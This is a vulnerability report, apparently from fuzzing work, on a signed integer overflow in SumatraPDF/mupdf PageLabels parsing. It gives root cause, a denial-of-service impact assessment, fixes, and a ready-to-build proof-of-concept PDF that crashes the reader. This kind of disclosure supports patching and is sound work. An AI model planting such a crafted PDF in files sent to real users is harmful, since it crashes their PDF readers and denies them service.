# sumatrapdf

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-190
**Upstream report**: [#5952](https://github.com/sumatrapdfreader/sumatrapdf/issues/5952)
**Evidence type**: UBSAN

---


## Finding 1: Signed integer overflow in PDF PageLabels parsing causes UBSAN crash (DoS)

- **Severity**: medium
- **CWE**: CWE-190
- **Sanitizer**: UndefinedBehaviorSanitizer (SIGILL / ud1 trap)
- **Location**: `src/EngineMupdf.cpp:2531 in BuildPageLabelRec (verifier record cited line 2522)`

**Root cause.** While parsing the PDF catalog's Root/PageLabels, BuildPageLabelRec evaluates 'pli.startAt = pdf_to_int(ctx, pdf_array_get(ctx, obj, i)) + 1;' for every even-indexed element of the /Nums array without an upper-bound check. When an attacker sets a /Nums key to 2147483647 (INT_MAX), the +1 overflows a signed int (signed integer overflow), which is undefined behavior in C/C++. This project is built with -fsanitize=undefined -fno-sanitize-recover=all, so clang inlines a ud1 (undefined instruction) trap for the non-recoverable UB and the program raises SIGILL at that point. The verifier recorded line 2522; the actual source line is 2531.

**Impact.** The confirmed impact is denial of service (DoS): anyone able to submit a malicious PDF (opening an attachment, an embedded PDF on a web page, etc.) can crash the process (SIGILL) in SumatraPDF or any application integrating mupdf 1.28.0-rc2 while parsing PageLabels. mupdf is embedded in many PDF readers, browser previewers, and e-book devices (Calibre/Kobo, etc.), so a remote PDF is the attack surface. In the current sanitizer build the wrapped value is caught by the following 'if (pli.startAt < 1) continue;', and no direct memory corruption was observed; however the expression is undefined behavior, and in an optimized release build the compiler may assume the overflow never happens and produce unpredictable behavior, so more severe consequences cannot be fully excluded. Honest assessment: the evidence supports DoS; there is no evidence of RCE or memory corruption.

**Remediation.** Add an upper-bound defense before the +1: (1) read the value and range-check it first, e.g. 'int v = pdf_to_int(ctx, pdf_array_get(ctx, obj, i)); if (v < 1 || v == INT_MAX) continue; pli.startAt = v + 1;'; (2) use pdf_to_int64 and clamp to (0, INT_MAX-1] to guarantee no signed overflow; (3) drop or relax -fno-sanitize-recover=all (keep recover mode and emit UBSAN logs instead of a hard SIGILL) — but that is only a mitigation; the real fix is to make the arithmetic mathematically overflow-free.

**Reproduction.**

- PoC file: `afl_crashes/r2_crashes_id:000001,sig:04,src:000092,time:20962,execs:6052,op:ext_UO,pos:283`
- Exit code: `132`

```
$ export ASAN_OPTIONS=abort_on_error=1:symbolize=1:detect_leaks=0
$ export UBSAN_OPTIONS=print_stacktrace=1:halt_on_error=1
$ ./engine_mupdf_fuzzer afl_crashes/r2_crashes_id:000001,sig:04,src:000092,time:20962,execs:6052,op:ext_UO,pos:283
Running LLVMFuzzerInitialize ...
continue...
/bin/bash: line 1: 598272 Illegal instruction     ./engine_mupdf_fuzzer "$CRASH" > /tmp/repro_sig04_agent.out 2>&1
EXIT_CODE=132

# control experiment (same binary, same PDF, only the /Nums key value changed):
#   value 2147483647 (INT_MAX)   -> SIGILL, exit 132
#   value changed to 100               -> exit 0, no crash
#   value changed to 2147483646        -> exit 0, no crash

# ptrace evidence (SIGILL with no ASAN output, captured via ptrace GETREGS):
#   signal 4 (SIGILL) at RIP=0x5641a64cc492, offset 0x5e6492 after PIE base correction
#   objdump: 0x5e6492 = 'ud1 (%eax),%eax' (UBSAN trap), BuildPageLabelRec+0x752
#   addr2line: 0x5e6492 -> BuildPageLabelRec(fz_context*, pdf_obj*, int, Vec<PageLabelInfo>&, int) EngineMupdf.cpp
```

**Reproducer command.**

```bash
# rebuild the trigger file from the POC text embedded in the report (any machine can do this):
cat > poc_pagelabels.pdf <<'POCEOF'
%PDF-1.5
1 0 obj
<< /Type /Catalog /Pages 2 0 R /PageLabels 5 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R 4 0 R] /Count 2 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R >>
endobj
4 0 obj
<< /Type /Page /Parent 2 0 R >>
endobj
5 0 obj
<< /Type /PageLabels /Nums [0 << /S /r >> 2147483647 /St 10 /P (page) >>] >>
endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000076 00000 n 
0000000139 00000 n 
0000000186 00000 n 
0000000233 00000 n 
trailer
<< /Size 6 /Root 1 0 R >>
startxref
325
%%EOF
POCEOF

# method A: reproduce with the already-built fuzzer binary (AFL++ instrumentation + ASAN/UBSAN, -fno-sanitize-recover=all)
# build: afl-clang-fast++ -fsanitize=address,undefined -fno-sanitize-recover=all harness.cpp ... -lFuzzingEngine
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 UBSAN_OPTIONS=print_stacktrace=1:halt_on_error=1 ./engine_mupdf_fuzzer poc_pagelabels.pdf
# expected: Illegal instruction (SIGILL), exit code 132

# method B: project-independent standalone UBSAN reproduction (proves INT_MAX+1 overflow is UB and detected by UBSAN)
cat > ub_demo.cpp <<'UBEOF'
#include <climits>
#include <cstdio>
int main() { int v = INT_MAX; int startAt = v + 1; if (startAt < 1) printf("wrapped %d\n", startAt); return 0; }
UBEOF
clang++ -std=c++17 -fsanitize=undefined -fno-sanitize-recover=all -o ub_demo ub_demo.cpp && ./ub_demo
# expected: 'runtime error: signed integer overflow: 2147483647 + 1 cannot be represented in type int'
```

---
